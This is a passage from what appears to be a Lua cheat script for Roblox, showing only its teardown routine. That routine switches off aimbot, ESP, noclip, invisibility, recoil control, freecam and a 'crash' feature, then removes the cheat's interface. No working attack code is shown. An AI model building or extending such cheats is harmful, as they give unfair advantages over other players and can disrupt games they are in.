-- teardown / registration ---------------------------------------------------
destroy = function()
    if ENV.se33da and ENV.se33da.id ~= BUILD_ID then
        return
    end
    pcall(function() loadingFinished = true end)
    pcall(function()
        if loading and loading.Parent then
            loading:Destroy()
        end
    end)
    pcall(cleanupFly)
    pcall(espClearAll)
    pcall(function() setFullbright(false) end)
    pcall(function() setNoclip(false) end)
    pcall(function() setInvisible(false) end)
    pcall(function() setFreecam(false) end)
    pcall(function() setRecoil(false) end)
    pcall(function() setAim(false) end)
    pcall(function() stopCrash() end)
    pcall(function() RunService:UnbindFromRenderStep("se33da_aim") end)
    pcall(function() RunService:UnbindFromRenderStep("se33da_recoil") end)
    pcall(function() RunService:UnbindFromRenderStep("se33da_freecam") end)

    for _, conn in ipairs(conns) do
        pcall(function() conn:Disconnect() end)
    end
    table.clear(conns)

    if screen then
        pcall(function() screen:Destroy() end)
    end
    if ENV.se33da and ENV.se33da.id == BUILD_ID then
        ENV.se33da = nil
    end
end

ENV.se33da = { id = BUILD_ID, destroy = destroy }

selectTab(1)
